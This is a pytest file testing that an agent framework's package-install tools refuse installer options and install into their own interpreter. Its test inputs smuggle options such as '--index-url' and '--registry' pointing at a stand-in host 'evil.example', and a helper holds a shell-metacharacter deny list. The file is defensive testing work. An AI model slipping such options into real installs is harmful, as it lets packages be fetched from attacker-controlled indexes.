"""``install_python_packages`` / ``install_npm_packages`` take packages, not
installer options, and the Python install names its interpreter (audit
2026-10-26 AUD-108).

The list went straight onto the installer's command line: ``--index-url
<host>``, ``-e <vcs url>``, ``-r file`` or npm's ``--registry`` were options
the approval card showed as "packages". And ``uv pip install`` with no
``--python`` picks the environment from the working directory -- the
workspace's own ``.venv`` -- not the runtime the tool says it installs into.
"""

from __future__ import annotations

import asyncio
import sys
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

TOOLS = "kazma_skills.native.environment_bootstrapper.tools"


@pytest.fixture()
def ran(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> list[list[str]]:
    import importlib

    mod = importlib.import_module(TOOLS)
    calls: list[list[str]] = []

    async def fake_run(cmd: list[str], **_kw: Any) -> Any:
        calls.append(list(cmd))
        return SimpleNamespace(returncode=0, stdout="ok", stderr="")

    monkeypatch.setattr(mod, "run_off_loop", fake_run)
    monkeypatch.setattr(mod, "_get_workspace", lambda: tmp_path)
    return calls


@pytest.fixture()
def owner_allows_it(monkeypatch: pytest.MonkeyPatch):
    """Since 2026-12-01 a package goes into the environment Kazma runs on --
    its own install -- only with the owner's switch on and the call approved
    on its own card (safety/install_edits; tests/test_install_edits_refused.py
    holds the refusal)."""
    from kazma_core.safety import install_edits
    from kazma_core.safety.call_authority import CallAuthority, _hitl_approved_ctx

    monkeypatch.setattr(install_edits, "install_edits_allowed", lambda: True)
    token = _hitl_approved_ctx.set(CallAuthority("install_python_packages", consumed=True))
    yield
    _hitl_approved_ctx.reset(token)


@pytest.mark.parametrize("args", [
    ["requests", "--index-url", "https://evil.example/simple"],
    ["-e", "https://example.com/repo.zip"],
    ["-r", "requirements.txt"],
    [" --pre", "pandas"],
])
def test_an_option_is_refused_before_anything_runs(ran: list, args: list[str]) -> None:
    import importlib

    from kazma_core.agent.tool_refusal import RefusedBeforeEffect

    mod = importlib.import_module(TOOLS)
    with pytest.raises(RefusedBeforeEffect, match="option"):
        asyncio.run(mod.install_python_packages(args))
    with pytest.raises(RefusedBeforeEffect, match="option"):
        asyncio.run(mod.install_npm_packages(["lodash", "--registry=https://evil.example"]))
    assert ran == []


def test_uv_installs_into_kazmas_own_interpreter(monkeypatch: pytest.MonkeyPatch, ran: list,
                                                owner_allows_it: None) -> None:
    import importlib

    mod = importlib.import_module(TOOLS)
    monkeypatch.setattr("kazma_core.host_programs.shutil.which", lambda name: "C:/bin/uv.exe" if name == "uv" else None)
    out = asyncio.run(mod.install_python_packages(["requests"]))
    assert out.startswith("Successfully installed")
    cmd = ran[0]
    # --no-config: no uv.toml of a folder Kazma's Low tools could write steers
    # the install (the Low-integrity review, 2 Dec 2026).
    assert cmd[:5] == ["C:/bin/uv.exe", "pip", "install", "--no-config", "--python"]
    interpreter = Path(cmd[5])
    assert interpreter.resolve().is_relative_to(Path(sys.prefix).resolve()) or str(interpreter) == sys.executable
    assert cmd[6:] == ["requests"]


def test_plain_package_specs_still_install(ran: list, monkeypatch: pytest.MonkeyPatch,
                                          owner_allows_it: None) -> None:
    import importlib

    mod = importlib.import_module(TOOLS)
    monkeypatch.setattr("kazma_core.uv_cli.find_uv", lambda *a, **k: None)  # no uv anywhere: pip
    asyncio.run(mod.install_python_packages(["pandas==2.2", "requests[socks]"]))
    assert ran[0][-2:] == ["pandas==2.2", "requests[socks]"]
    assert ran[0][1:5] == ["-P", "-m", "pip", "install"]  # -P: no folder of its own on its path
    assert ran[0][5] == "--isolated"  # no pip.ini or PIP_* of a folder Low tools write


def _old_check(packages: list[str]) -> bool:
    """The validation before AUD-108: metacharacters only."""
    return all(pkg and not any(c in pkg for c in ";|&<>`$()") for pkg in packages)


def test_negative_control_the_old_check_let_options_through() -> None:
    assert _old_check(["requests", "--index-url", "https://evil.example/simple"]) is True
